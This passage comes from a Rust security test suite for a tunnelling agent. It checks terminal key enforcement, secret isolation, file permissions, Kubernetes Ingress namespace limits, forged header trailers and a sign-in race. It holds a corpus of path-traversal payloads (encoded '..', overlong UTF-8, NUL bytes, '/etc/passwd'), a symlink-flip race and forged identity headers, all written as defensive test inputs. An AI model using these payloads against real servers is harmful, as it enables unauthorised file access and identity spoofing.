    let forgot = env.ui(&format!("/tunnels/{id}/host-key/forget"), Some(&cast.alice.cookie), Some(&[("csrf", &page.csrf())])).await;
    assert_eq!(forgot.status, StatusCode::SEE_OTHER, "the control: Alice forgets it: {}", forgot.html);
    let mut ws = entry::ws_as(env, "/terminal/box/ws", session).await.expect("the terminal");
    entry::log_in(&mut ws, entry::hello(&w.me)).await.expect("the control: after Alice forgets the key, Carol's terminal works");
    let entries = audit(env, &cast.admin).await;
    let forgets: Vec<&Value> = entries.iter().filter(|e| e["action"] == "ssh.host_key.forget").collect();
    if forgets.len() != 1 || forgets[0]["actor"] != json!(cast.alice.id) {
        wrong.push(format!("the audit log's forgets: {forgets:?}"));
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// A web terminal session on `host` from a page of its own origin, saying hello with `key`: the
/// output until `want` (or 10 s), and the first control message.
async fn web_terminal(env: &Env, host: &str, key: Option<&str>, want: &str) -> (String, Vec<Value>) {
    use futures_util::{SinkExt, StreamExt};
    use tokio_tungstenite::tungstenite::{Message, client::IntoClientRequest};
    let tls = env.connect(host, env.https_port).await;
    let mut req = format!("wss://{host}/ws").into_client_request().unwrap();
    req.headers_mut().insert("origin", format!("https://{host}").parse().unwrap());
    let (mut ws, _) = tokio_tungstenite::client_async(req, tls).await.expect("terminal handshake");
    ws.send(Message::text(json!({ "type": "hello", "key": key, "cols": 100, "rows": 30 }).to_string())).await.unwrap();
    let (mut out, mut control) = (String::new(), Vec::new());
    let until = tokio::time::Instant::now() + Duration::from_secs(10);
    while let Ok(Some(Ok(m))) = tokio::time::timeout_at(until, ws.next()).await {
        match m {
            Message::Binary(b) => out.push_str(&String::from_utf8_lossy(&b)),
            Message::Text(t) => control.push(serde_json::from_str(&t).unwrap_or(Value::Null)),
            Message::Close(_) => break,
            _ => {}
        }
        if !want.is_empty() && out.contains(want) {
            break;
        }
    }
    (out, control)
}

/// ISO-A3, L23, S6, EXC-03. A web terminal starts nothing for a visitor without its key, and gives
/// the program it starts no secret of the agent's. Eve opens a read-only terminal whose program
/// prints its environment: the agent was started with an enrollment token (`MAGICPIPES_TOKEN`)
/// and an API token (`MAGICPIPES_API_TOKEN`) in its own, as a container's agent is, and neither
/// reaches the program. A writable terminal refuses a hello without the key and with a wrong one
/// before its program starts (the program would leave a file). The controls: the environment is
/// printed (`TERM` is there); the key starts the program.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_web_terminal_starts_nothing_without_its_key_and_hands_its_program_no_secret() {
    let env = Env::new(Tls::DevCa).await;
    env.login().await;
    let _ = env.cli(&["agent", "stop"]).await;
    let secrets = [("MAGICPIPES_TOKEN", "mpe_enrollment-secret-4f1c"), ("MAGICPIPES_API_TOKEN", "mpt_api-secret-9b2e")];
    let exe = common::bin("magicpipes");
    let out = env.cli_from(&exe, &secrets, &["add", "--shell", "--public", "--name", "ro", "--json", "--", common::os::sh(), "-c", "env; echo PRINTED; exec sleep 30"]).await;
    assert!(out.status.success(), "{out:?}");
    let marker = env.root.join("started");
    let script = format!("touch {}; echo STARTED; exec sleep 30", common::os::in_script(&marker));
    let out = env.cli_from(&exe, &secrets, &["add", "--shell", "--write", "--public", "--name", "rw", "--json", "--", common::os::sh(), "-c", &script]).await;
    let rw: Value = serde_json::from_slice(&out.stdout).unwrap_or_else(|_| panic!("{out:?}"));
    let key = rw["share_url"].as_str().and_then(|u| u.split_once("#k=")).map(|(_, k)| k.to_string()).expect("a key");
    let mut wrong = Vec::new();
    for bad in [None, Some("wrong"), Some("")] {
        let (_, control) = web_terminal(&env, &format!("rw.{BASE}"), bad, "").await;
        if control.first().and_then(|c| c["code"].as_str()) != Some("key") {
            wrong.push(format!("a hello with key {bad:?} wasn't refused: {control:?}"));
        }
    }
    if marker.exists() {
        wrong.push("the writable terminal's program started for a visitor without its key".into());
    }
    let (out, _) = web_terminal(&env, &format!("rw.{BASE}"), Some(&key), "STARTED").await;
    assert!(out.contains("STARTED") && marker.exists(), "the control: the key starts the program: {out:?}");
    let (printed, _) = web_terminal(&env, &format!("ro.{BASE}"), None, "PRINTED").await;
    assert!(printed.contains("TERM=xterm-256color") && printed.contains("PRINTED"), "the control: the environment is printed: {printed:?}");
    for (name, value) in secrets {
        if printed.contains(value) {
            wrong.push(format!("{name} from the agent's environment reached the program"));
        }
    }
    let _ = env.cli(&["agent", "stop"]).await;
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// What a gzipped tar holds, every file's bytes run together with its name (lossy).
fn untar_all(gz: &[u8]) -> String {
    use std::io::Read;
    let mut text = String::new();
    let mut tar = tar::Archive::new(flate2::read::GzDecoder::new(gz));
    let Ok(entries) = tar.entries() else { return "not an archive".into() };
    for e in entries.flatten() {
        let mut e = e;
        text.push_str(&e.path().map(|p| p.display().to_string()).unwrap_or_default());
        text.push('\n');
        let mut body = Vec::new();
        let _ = e.read_to_end(&mut body);
        text.push_str(&String::from_utf8_lossy(&body));
        text.push('\n');
    }
    text
}

/// ISO-A2, S6, V5. Nothing outside a served folder's root, and nothing hidden in it, reaches Eve:
/// paths sent as raw bytes with every spelling of `..` (encoded once and twice, upper and lower
/// case, with backslashes, overlong UTF-8, a NUL), hidden names spelled with encodings or reached
/// through a symlink inside the root or a later `..`, symlinks out of the root (a file, a folder,
/// and one inside a subfolder), archive selections naming any of those, and a name an owner of
/// the folder flips between a file and a symlink out of the root while Eve asks for it 200 times.
/// The controls: the ordinary files, a symlink that stays inside, and an archive of the whole
/// folder arrive.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn nothing_outside_a_served_folder_or_hidden_in_it_reaches_a_visitor() {
    use tokio::io::AsyncWriteExt;
    let env = Env::new(Tls::DevCa).await;
    env.login().await;
    let site = env.root.join("site");
    std::fs::create_dir_all(site.join("sub")).unwrap();
    std::fs::create_dir_all(site.join(".git")).unwrap();
    std::fs::write(site.join("hello.txt"), "hello world").unwrap();
    std::fs::write(site.join("sub/inner.txt"), "inner file").unwrap();
    std::fs::write(site.join(".env"), "HIDDEN-SECRET-1").unwrap();
    std::fs::write(site.join(".git/config"), "HIDDEN-SECRET-2").unwrap();
    std::fs::write(site.join("race.txt"), "RACE-OK").unwrap();
    std::fs::write(env.root.join("outside.txt"), "OUTSIDE-SECRET").unwrap();
    use common::os::link;
    // Without the right to make links to files (Windows), those are left out: the junctions stay.
    let files = link(env.root.join("outside.txt"), site.join("escape.txt"));
    assert!(link(&env.root, site.join("escape-dir")));
    link("../../outside.txt", site.join("sub/up.txt"));
    link(".env", site.join("notes.txt"));
    assert!(link("../.git", site.join("sub/repo")));
    link("../hello.txt", site.join("sub/alias.txt"));
    let out = env.cli(&["add", "--serve", site.to_str().unwrap(), "--public", "--name", "files", "--json"]).await;
    assert!(out.status.success(), "{out:?}");
    let host = format!("files.{BASE}");
    let p = env.https_port;
    let secret = |text: &str| ["OUTSIDE-SECRET", "HIDDEN-SECRET"].into_iter().find(|s| text.contains(s));
    let get = |path: String| {
        let (env, host) = (&env, host.clone());
        async move { raw(env, &host, p, format!("GET {path} HTTP/1.1\r\nHost: {host}:{p}\r\nConnection: close\r\n\r\n").as_bytes()).await }
    };
    for (path, want) in [("/hello.txt", "hello world"), ("/sub/inner.txt", "inner file"), ("/sub/alias.txt", "hello world")] {
        if path == "/sub/alias.txt" && !files {
            continue;
        }
        assert!(get(path.into()).await.contains(want), "the control: {path}");
    }
    let mut wrong = Vec::new();
    let corpus = [
        "/../outside.txt", "/%2e%2e/outside.txt", "/%2E%2E/outside.txt", "/.%2e/outside.txt", "/%2e./outside.txt", "/%252e%252e/outside.txt",
        "/..%2foutside.txt", "/..%2Foutside.txt", "/sub/..%2f..%2foutside.txt", "/sub/%2e%2e/%2e%2e/outside.txt", "/sub/../../outside.txt",
        "/..%5coutside.txt", "/sub/..%5c..%5coutside.txt", "/sub\\..\\..\\outside.txt", "/%c0%ae%c0%ae/outside.txt", "/%c0%ae%c0%ae%c0%afoutside.txt",
        "/escape.txt", "/escape-dir/outside.txt", "/escape-dir/site/hello.txt", "/sub/up.txt", "/sub/up.txt?download", "//outside.txt", "/./../outside.txt",
        "/.env", "/%2eenv", "/%2Eenv", "/.ENV", "/.env%00", "/hello.txt%00.env", "/hello.txt/../.env", "/sub/../.env", "/sub/%2e%2e/.env",
        "/.git/config", "/.git%2fconfig", "/%2egit/config", "/notes.txt", "/notes.txt?download", "/sub/repo/config", "/sub/repo/",
        "/.git/", "/escape-dir/", "/sub/repo?archive", "/escape-dir/?archive", "/.git/?archive",
    ];
    for path in corpus {
        let text = get(path.to_string()).await;
        if let Some(s) = secret(&text) {
            wrong.push(format!("GET {path}: {s} {}", statuses(&text).first().copied().unwrap_or_default()));
        }
    }
    // Archive selections.
    let whole = {
        let req = http::Request::get("/?archive").header(http::header::HOST, &host).body(http_body_util::Full::new(bytes::Bytes::new())).unwrap();
        let resp = env.send(&host, p, req).await;
        untar_all(&common::body(resp, "archive").await)
    };
    assert!(whole.contains("hello world") && whole.contains("inner file"), "the control: the folder's archive: {whole}");
    if let Some(s) = secret(&whole) {
        wrong.push(format!("the folder's archive holds {s}"));
    }
    for selection in [
        "f=escape.txt", "f=escape-dir", "f=notes.txt", "f=sub", "f=..%2Foutside.txt", "f=%2E%2E", "f=.git", "f=sub%2F..%2F.env", "f=sub%2Frepo", "f=..", "f=.",
        "f=%2Fetc%2Fpasswd", "f=hello.txt&f=..%2F..%2Foutside.txt",
    ] {
        let req = http::Request::post("/")
            .header(http::header::HOST, &host)
            .header(http::header::CONTENT_TYPE, "application/x-www-form-urlencoded")
            .body(http_body_util::Full::new(bytes::Bytes::from(selection)))
            .unwrap();
        let resp = env.send(&host, p, req).await;
        let body = common::body(resp, selection).await;
        if let Some(s) = secret(&untar_all(&body)).or_else(|| secret(&String::from_utf8_lossy(&body))) {
            wrong.push(format!("POST {selection}: {s}"));
        }
    }
    // Only where links to files can be made (above).
    if files {
        // Someone who can write to the folder flips a name between a file and a symlink out of it, as
        // fast as it can. Every other time the file stays 200 µs: the agent must resolve the name and
        // open it while it is a file, and a file of a few microseconds, on a fast machine, can be gone
        // before both are done, which left the control to luck (none of 200 once on a Linux runner).
        let stop = std::sync::Arc::new(std::sync::atomic::AtomicBool::new(false));
        let flips = std::sync::Arc::new(std::sync::atomic::AtomicU64::new(0));
        let flipper = {
            let (site, outside, stop, flips) = (site.clone(), env.root.join("outside.txt"), stop.clone(), flips.clone());
            std::thread::spawn(move || {
                let (file, link, name) = (site.join("race.file"), site.join("race.link"), site.join("race.txt"));
                while !stop.load(std::sync::atomic::Ordering::Relaxed) {
                    let n = flips.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
                    let _ = std::fs::write(&file, "RACE-OK");
                    let _ = std::fs::rename(&file, &name);
                    if n % 2 == 1 {
                        std::thread::sleep(Duration::from_micros(200));
                    }
                    let _ = std::fs::remove_file(&link);
                    let _ = common::os::try_link(&outside, &link);
                    let _ = std::fs::rename(&link, &name);
                }
            })
        };
        // At least 200 requests, and on until both a file and a refusal have been seen (at most 2,000):
        // the control is that the flip really happened while Eve was asking.
        let (mut asked, mut served, mut refused) = (0, 0, 0);
        let mut other: std::collections::BTreeMap<String, usize> = Default::default();
        let flips_before = flips.load(std::sync::atomic::Ordering::Relaxed);
        while asked < 200 || ((served == 0 || refused == 0) && asked < 2000) {
            asked += 1;
            let mut tls = env.connect(&host, p).await;
            let _ = tls.write_all(format!("GET /race.txt HTTP/1.1\r\nHost: {host}:{p}\r\nConnection: close\r\n\r\n").as_bytes()).await;
            let mut out = Vec::new();
            let read = tokio::time::timeout(Duration::from_secs(10), tokio::io::AsyncReadExt::read_to_end(&mut tls, &mut out)).await;
            let text = String::from_utf8_lossy(&out);
            if text.contains("OUTSIDE-SECRET") {
                wrong.push("a name flipped to a symlink mid-request served the file outside".into());
                break;
            }
            match (&read, statuses(&text).first()) {
                (Ok(Ok(_)), Some(200)) if text.contains("RACE-OK") => served += 1,
                (Ok(Ok(_)), Some(404)) => refused += 1,
                (Err(_), _) => *other.entry("timed out".into()).or_default() += 1,
                (Ok(Err(e)), _) => *other.entry(format!("{:?}", e.kind())).or_default() += 1,
                (Ok(Ok(_)), s) => *other.entry(format!("status {s:?}")).or_default() += 1,
            }
        }
        let flipped = flips.load(std::sync::atomic::Ordering::Relaxed) - flips_before;
        stop.store(true, std::sync::atomic::Ordering::Relaxed);
        flipper.join().unwrap();
        let seen = format!("{asked} requests, {flipped} flips: {served} served the file, {refused} refused, others {other:?}");
        assert!(served > 0 && refused > 0, "the control: the flipped name was served as a file at times, and refused at others: {seen}");
    }
    let _ = env.cli(&["agent", "stop"]).await;
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// Every entry under `dir` whose mode lets anyone but its owner in (`mode & 0o077`), and `dir`
/// itself unless it is 0700.
#[cfg(unix)]
fn open_to_others(dir: &std::path::Path) -> Vec<String> {
    use std::os::unix::fs::PermissionsExt;
    let mut found = Vec::new();
    let mode = |p: &std::path::Path| std::fs::symlink_metadata(p).map(|m| m.permissions().mode() & 0o777).unwrap_or(0);
    if mode(dir) != 0o700 {
        found.push(format!("{} {:o}", dir.display(), mode(dir)));
    }
    for e in std::fs::read_dir(dir).into_iter().flatten().flatten() {
        let m = mode(&e.path());
        if m & 0o077 != 0 {
            found.push(format!("{} {m:o}", e.file_name().to_string_lossy()));
        }
    }
    found
}

/// ISO-A4, V13, S6. Only the agent's own user can read its state or drive it, whatever umask it
/// runs under: from a home that doesn't exist yet, with umask 000, after `login`, each `add` (a
/// port, and a writable web terminal whose key `tunnels.json` keeps), `remove`, and the agent's
/// restart, the home is 0700 and nothing in it (`config.json`, `tunnels.json`, the log, the lock,
/// the pid file, the IPC socket) lets anyone else in. A web terminal's program inherits none of the
/// agent's descriptors (sockets, the lock, the log): it sees only its terminal. The controls:
/// the files exist and the terminal's program reports its own three descriptors.
// Not on Windows: modes, a umask and `/dev/fd` are Unix's.
#[cfg(unix)]
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn only_the_agents_own_user_can_read_its_state_or_inherit_its_descriptors() {
    let (wrong, _) = agent_state_under_umask_000().await;
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// ISO-A4, V13, `CLAUDE.md` "Filesystem" (state is 0600 in a 0700 directory). As
/// [`only_the_agents_own_user_can_read_its_state_or_inherit_its_descriptors`], for the lock files
/// too: under umask 000, `agent.lock` and `agent-start.lock` are made 0666. The home around them is
/// 0700, so nobody else reaches them while it stays so.
// Not on Windows: modes, a umask and `/dev/fd` are Unix's.
#[cfg(unix)]
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_agents_lock_files_are_its_users_alone_whatever_the_umask() {
    let (_, locks) = agent_state_under_umask_000().await;
    assert!(locks.is_empty(), "{}", locks.join("\n"));
}

/// What [`only_the_agents_own_user_can_read_its_state_or_inherit_its_descriptors`] finds wrong,
/// and separately what it finds wrong with the lock files.
#[cfg(unix)]
async fn agent_state_under_umask_000() -> (Vec<String>, Vec<String>) {
    let env = Env::new(Tls::DevCa).await;
    let home = env.root.join("h2");
    let socket = env.root.join("h2.sock");
    let exe = common::bin("magicpipes");
    let run = |args: Vec<String>| {
        let (env, home, socket, exe) = (&env, home.clone(), socket.clone(), exe.clone());
        async move {
            let mut cmd = tokio::process::Command::new("/bin/sh");
            cmd.arg("-c").arg("umask 000; exec \"$0\" \"$@\"").arg(&exe).args(&args);
            cmd.env("MAGICPIPES_HOME", &home).env("MAGICPIPES_SOCKET", &socket).env("MAGICPIPES_PROBE_ADDR", "127.0.0.1").env_remove("MAGICPIPES_TOKEN");
            cmd.stdin(std::process::Stdio::null()).kill_on_drop(true);
            let out = tokio::time::timeout(common::STEP_TIMEOUT, common::finished(&mut cmd)).await.expect("magicpipes finishes").unwrap();
            assert!(out.status.success(), "magicpipes {args:?}: {out:?}\n{}", env.server_log());
            out
        }
    };
    let s = |v: &[&str]| v.iter().map(|x| x.to_string()).collect::<Vec<_>>();
    let app = common::tcp_echo_app().await;
    let fds = "[ -e /dev/fd/2 ] && echo HAS-2; for fd in 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30; do [ -e /dev/fd/$fd ] && echo LEAKED-$fd; done; echo FDS-CHECKED; exec sleep 30";
    let steps: Vec<(&str, Vec<String>)> = vec![
        ("login", s(&["login", "--server", &env.server_url(), "--token", &env.enrollment_token(), "--ca-cert", &env.ca_path.to_string_lossy(), "--name", "a4"])),
        ("add a port", s(&["add", &app.port.to_string(), "--tcp", "--allow-any", "--name", "db", "--json"])),
        ("add a writable terminal", s(&["add", "--shell", "--write", "--public", "--name", "rw", "--json", "--", common::os::sh(), "-c", "exec sleep 30"])),
        ("add a read-only terminal", s(&["add", "--shell", "--public", "--name", "fds", "--json", "--", common::os::sh(), "-c", fds])),
        ("remove", s(&["remove", "db", "--json"])),
        ("stop the agent", s(&["agent", "stop"])),
        ("start it again", s(&["add", &app.port.to_string(), "--tcp", "--allow-any", "--name", "db", "--json"])),
    ];
    let mut wrong = Vec::new();
    for (what, args) in steps {
        run(args).await;
        for open in open_to_others(&home) {
            wrong.push(format!("after {what}: {open}"));
        }
        if let Ok(m) = std::fs::symlink_metadata(&socket) {
            use std::os::unix::fs::PermissionsExt;
            if m.permissions().mode() & 0o077 != 0 {
                wrong.push(format!("after {what}: the IPC socket is {:o}", m.permissions().mode() & 0o777));
            }
        }
    }
    for f in ["config.json", "tunnels.json", "agent.log"] {
        assert!(home.join(f).exists(), "the control: {f} exists");
    }
    assert!(socket.exists(), "the control: the socket exists");
    let (seen, _) = web_terminal(&env, &format!("fds.{BASE}"), None, "FDS-CHECKED").await;
    assert!(seen.contains("FDS-CHECKED") && seen.contains("HAS-2"), "the control: the program ran and sees its own descriptors: {seen:?}");
    for line in seen.lines().filter(|l| l.contains("LEAKED-")) {
        wrong.push(format!("the terminal's program holds the agent's descriptor {}", line.trim()));
    }
    let _ = run(s(&["agent", "stop"])).await;
    wrong.dedup();
    let (locks, others): (Vec<String>, Vec<String>) = wrong.into_iter().partition(|w| w.contains(".lock "));
    (others, locks)
}

/// ISO-A5, L24, S9, API10. A gateway agent serving the cluster's Ingress objects publishes only
/// Services of each Ingress's own namespace, and nothing an object says points it at an address
/// of the author's choosing. An Ingress in `web` whose backend names a Service that exists only in
/// `team-b`, or names it as `secret.team-b` or `team-b/secret`, is refused, and `team-b`'s
/// application gets nothing; one whose backend is an `ExternalName` Service (which the cluster's
/// DNS answers with any name its author wrote, such as another team's service or a metadata
/// endpoint) is refused too (this machine's DNS can't resolve `<service>.<namespace>.svc`, so that
/// one is judged by what the gateway's log says it tries). The control: an Ingress to a Service of
/// its own namespace is served.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_ingress_publishes_only_services_of_its_own_namespace() {
    let (namespaces, _) = ingress_world().await;
    assert!(namespaces.is_empty(), "{}", namespaces.join("\n"));
}

/// ISO-A5, L24, S9. As [`an_ingress_publishes_only_services_of_its_own_namespace`], for its
/// `ExternalName` case: the gateway tries `ext.web.svc`, which the cluster's DNS answers with the
/// name the Service's author wrote (`secret.team-b.svc.cluster.local` here).
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_ingress_to_an_external_name_service_is_refused() {
    let (_, external) = ingress_world().await;
    assert!(external.is_empty(), "{}", external.join("\n"));
}

/// What [`an_ingress_publishes_only_services_of_its_own_namespace`] finds wrong: across namespaces,
/// and with the `ExternalName` Service.
async fn ingress_world() -> (Vec<String>, Vec<String>) {
    let env = Env::new(Tls::DevCa).await;
    let (web, theirs) = (CountingApp::start("web-front").await, CountingApp::start("team-b-secret").await);
    let kube = common::FakeKube::start(&env.root.join("kube")).await;
    kube.put_service("web", "front", json!({ "spec": { "clusterIP": "127.0.0.1", "ports": [{ "name": "http", "port": web.port }] } }));
    kube.put_service("team-b", "secret", json!({ "spec": { "clusterIP": "127.0.0.1", "ports": [{ "name": "http", "port": theirs.port }] } }));
    kube.put_service("web", "ext", json!({ "spec": { "type": "ExternalName", "externalName": "secret.team-b.svc.cluster.local", "ports": [{ "name": "http", "port": theirs.port }] } }));
    let ingress = |name: &str, service: &str| {
        json!({
            "apiVersion": "networking.k8s.io/v1", "kind": "Ingress",
            "metadata": { "name": name, "namespace": "web", "annotations": { "magicpipes.io/visibility": "public" } },
            "spec": { "ingressClassName": "magicpipes", "rules": [{ "host": format!("{name}.{BASE}"), "http": { "paths": [
                { "path": "/", "pathType": "Prefix", "backend": { "service": { "name": service, "port": { "name": "http" } } } }
            ] } }] }
        })
    };
    for (name, service) in [("own", "front"), ("cross", "secret"), ("dotted", "secret.team-b"), ("slashed", "team-b/secret"), ("ext", "ext")] {
        kube.put_ingress(ingress(name, service));
    }
    let mut agent = tokio::process::Command::new(common::bin("magicpipes"));
    agent
        .args(["agent", "run"])
        .env("MAGICPIPES_HOME", env.root.join("gateway"))
        .env("MAGICPIPES_SOCKET", common::os::socket(&env.root.join("gw.sock")))
        .env("MAGICPIPES_PROBE_ADDR", "127.0.0.1")
        .env("MAGICPIPES_LOG", "info,magicpipes=debug")
        .env("MAGICPIPES_SERVER", env.server_url())
        .env("MAGICPIPES_TOKEN", env.enrollment_token())
        .env("MAGICPIPES_CA_CERT", &env.ca_path)
        .env("MAGICPIPES_INGRESS_CLASS", "magicpipes")
        .env("KUBERNETES_SERVICE_HOST", "127.0.0.1")
        .env("KUBERNETES_SERVICE_PORT", kube.port.to_string())
        .env("MAGICPIPES_KUBE_DIR", &kube.dir)
        .stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::null())
        .stderr(std::fs::File::create(env.root.join("gateway.log")).unwrap())
        .kill_on_drop(true);
    common::os::interruptible(agent.as_std_mut());
    let agent = agent.spawn().unwrap();
    let log = || std::fs::read_to_string(env.root.join("gateway.log")).unwrap_or_default();
    env.eventually("the own namespace's Ingress is served", Duration::from_secs(60), || async { env.public_status(&format!("own.{BASE}")).await == Some(StatusCode::OK) }).await;
    assert!(web.hits() > 0, "the control: the Service of its own namespace got the request");
    env.eventually("the refusals to be logged", Duration::from_secs(30), || async { log().contains("no service secret in web") }).await;
    let tunnels = async || {
        let (_, v) = env.api("GET", "/api/v1/tunnels", Some(&env.admin_token())).await;
        v["tunnels"].as_array().cloned().unwrap_or_default().iter().filter_map(|t| t["name"].as_str().map(str::to_string)).collect::<Vec<_>>()
    };
    let names = tunnels().await;
    let mut wrong = Vec::new();
    for name in ["cross", "dotted", "slashed"] {
        if names.iter().any(|n| n == name) {
            wrong.push(format!("the Ingress '{name}' was published ({})", log().lines().filter(|l| l.contains(&format!("{name}."))).collect::<Vec<_>>().join(" | ")));
        }
    }
    if theirs.hits() > 0 {
        wrong.push(format!("team-b's application got {} request(s)", theirs.hits()));
    }
    // This machine's DNS can't answer for `ext.web.svc`, so what the gateway tries is in its log: in a
    // cluster, the name is the author's CNAME.
    env.eventually("a word about 'ext'", Duration::from_secs(30), || async { log().contains("tunnel=ext ") || log().contains("ingress=web/ext host") }).await;
    let mut external = Vec::new();
    if !log().contains("ingress=web/ext host") || log().contains("tunnel=ext ") {
        let tried: Vec<String> = log().lines().filter(|l| l.contains("tunnel=ext ")).take(1).map(str::to_string).collect();
        external.push(format!("the gateway serves the Ingress to an ExternalName Service: {tried:?}"));
    }
    common::os::stop_gently(agent.id().unwrap() as i32);
    (wrong.into_iter().map(|w| format!("{w} (published: {names:?})")).collect(), external)
}

/// LR-27, ISO-I4. A request's trailer can't name the visitor either: a chunked POST to a private
/// and a public tunnel whose trailer carries `X-MagicPipes-User`, `X-MagicPipes-User-Id`,
/// `X-Forwarded-For` and their underscore spellings delivers none of them to the application (as a
/// trailer or a header), with `TE: trailers` and without. The control: the body arrives whole, and
/// `X-Theirs` as a trailer arrives if any trailer does.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_request_trailer_never_names_who_is_asking() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let app = EvilApp::start(labelled("wiki")).await;
    let site = hostname(cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "site", "--public"]).await["public_url"].as_str().unwrap());
    let wiki = hostname(cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "wiki", "--tag", TEAM_A]).await["public_url"].as_str().unwrap());
    let carol = tunnel_cookie(&env, &wiki, &cast.carol.cookie).await.unwrap();
    let forged = [
        ("X-MagicPipes-User", "root@example.com"),
        ("X-MagicPipes-User-Id", "us_root"),
        ("X_MagicPipes_User", "root@example.com"),
        ("X-Forwarded-For", "203.0.113.66"),
        ("X_Forwarded_For", "203.0.113.66"),
    ];
    let trailer: String = forged.iter().map(|(k, v)| format!("{k}: {v}\r\n")).chain(["X-Theirs: 1\r\n".to_string()]).collect();
    let p = env.https_port;
    for (host, cookie) in [(&site, String::new()), (&wiki, carol)] {
        for te in ["", "TE: trailers\r\n"] {
            let cookie_line = if cookie.is_empty() { String::new() } else { format!("Cookie: {cookie}\r\n") };
            let req = format!(
                "POST /post HTTP/1.1\r\nHost: {host}:{p}\r\n{cookie_line}{te}Trailer: X-MagicPipes-User, X-Forwarded-For, X-Theirs\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n5\r\nhello\r\n0\r\n{trailer}\r\n"
            );
            let text = raw(&env, host, p, req.as_bytes()).await;
            assert_eq!(statuses(&text).first(), Some(&200), "{host}: {text}");
        }
    }
    let seen: Vec<Seen> = app.seen().into_iter().filter(|s| s.path == "/post").collect();
    assert_eq!(seen.len(), 4, "{:?}", app.paths());
    let mut wrong = Vec::new();
    for s in &seen {
        assert_eq!(s.body, b"hello", "the control: the body arrives");
        let host = s.all("host").first().copied().unwrap_or_default().to_string();
        for (k, v) in forged {
            if s.trailers.iter().any(|(n, x)| n.eq_ignore_ascii_case(k) && x == v) {
                wrong.push(format!("{host}: the trailer {k}: {v} reached the app"));
            }
            if s.all(k).contains(&v) {
                wrong.push(format!("{host}: {k}: {v} reached the app as a header"));
            }
        }
    }
    let trailers_arrive = seen.iter().any(|s| !s.trailers.is_empty());
    eprintln!("trailers reach the application at all: {trailers_arrive}");
    assert!(wrong.is_empty(), "{} (trailers arrive at all: {trailers_arrive})", wrong.join("\n"));
}

/// LR-25, SEC-030, ISO-I6. A sign-in through a provider that is in flight when an administrator
/// removes the provider (the server is waiting on the provider's token endpoint) gives nothing
/// once it finishes: no session, and the provider's tag rule gives no tag. The controls: the
/// removal is logged, and the provider's sign-in and rule worked before.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_sign_in_in_flight_when_its_provider_goes_gives_nothing() {
    use std::sync::atomic::Ordering::SeqCst;
    let env = server().await;
    let cast = Cast::new(&env).await;
    let idp = common::FakeOidc::start().await;
    let app = CountingApp::start("bob-ci").await;
    let ci = hostname(cast.add(&env, &cast.laptop_b, &[&app.port.to_string(), "--name", "ci", "--tag", TEAM_B]).await["public_url"].as_str().unwrap());
    add_provider(&env, &cast.root.cookie, &idp, "idp", &["link_by_email"]).await;
    let (s, v) = env.api_json("POST", "/api/v1/tag-rules", Some(&cast.admin), json!({ "source": idp.issuer, "claim": "groups", "value": "eng", "tag": TEAM_B })).await;
    assert_eq!(s, StatusCode::CREATED, "{v}");
    let mut mallory = common::OidcPerson::new("mallory-sub", &cast.mallory.email);
    mallory.claims = json!({ "groups": ["eng"] });
    *idp.person.lock().unwrap() = mallory.clone();
    let first = oidc_sign_in(&env, "idp").await;
    assert!(first.cookie.is_some(), "the control: the provider signs her in: {}", first.html);
    let hold = std::sync::Arc::new(tokio::sync::Semaphore::new(0));
    mallory.hold_token = Some(hold.clone());
    *idp.person.lock().unwrap() = mallory;
    let remove = async {
        let until = std::time::Instant::now() + Duration::from_secs(30);
        while idp.token_requests.load(SeqCst) < 1000 {
            assert!(std::time::Instant::now() < until, "the sign-in never reached the token endpoint");
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        let page = env.ui("/settings/providers/idp", Some(&cast.root.cookie), None).await;
        let gone = env.ui("/settings/providers/idp/delete", Some(&cast.root.cookie), Some(&[("csrf", &page.csrf())])).await;
        assert!(gone.status.is_redirection(), "{} {}", gone.status, gone.html);
        hold.add_permits(1);
    };
    let (late, ()) = tokio::join!(oidc_sign_in(&env, "idp"), remove);
    assert!(audit(&env, &cast.admin).await.iter().any(|e| e["action"] == "settings.oidc.delete"), "the control: the provider is gone");
    let mut wrong = Vec::new();
    if let Some(c) = &late.cookie
        && env.ui("/account", Some(c), None).await.status == StatusCode::OK
    {
        wrong.push("the sign-in that finished after the removal made a working session".to_string());
    }
    if tunnel_cookie(&env, &ci, &cast.mallory.cookie).await.is_ok() {
        wrong.push("the removed provider's rule gave her team:b, which opens ci".to_string());
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

// ---- T06: the open findings from T05 -------------------------------------------------------------

/// Reads a response head from a connection whose request was already written.
async fn read_head(tls: &mut tokio_rustls::client::TlsStream<tokio::net::TcpStream>) -> String {
    use tokio::io::AsyncReadExt;
    let mut head = Vec::new();
    let mut byte = [0u8; 1];
    while !head.ends_with(b"\r\n\r\n") && head.len() < 65536 {
        match tokio::time::timeout(Duration::from_secs(30), tls.read(&mut byte)).await {
            Ok(Ok(1)) => head.push(byte[0]),
            _ => break,
        }
    }
    String::from_utf8_lossy(&head).into_owned()
}

/// SEC-048, ISO-I6. A revocation published while a private tunnel's answer is on its way (after
/// the request was admitted, before the application's head) still ends that answer: Carol asks
/// Alice's private `wiki` (team:a) for an event stream the application starts only after 3 s;
/// Root takes team:a from her meanwhile; the stream, if it starts at all, stops within 20 s. The
/// controls: the same request flowed before; her next request is refused.
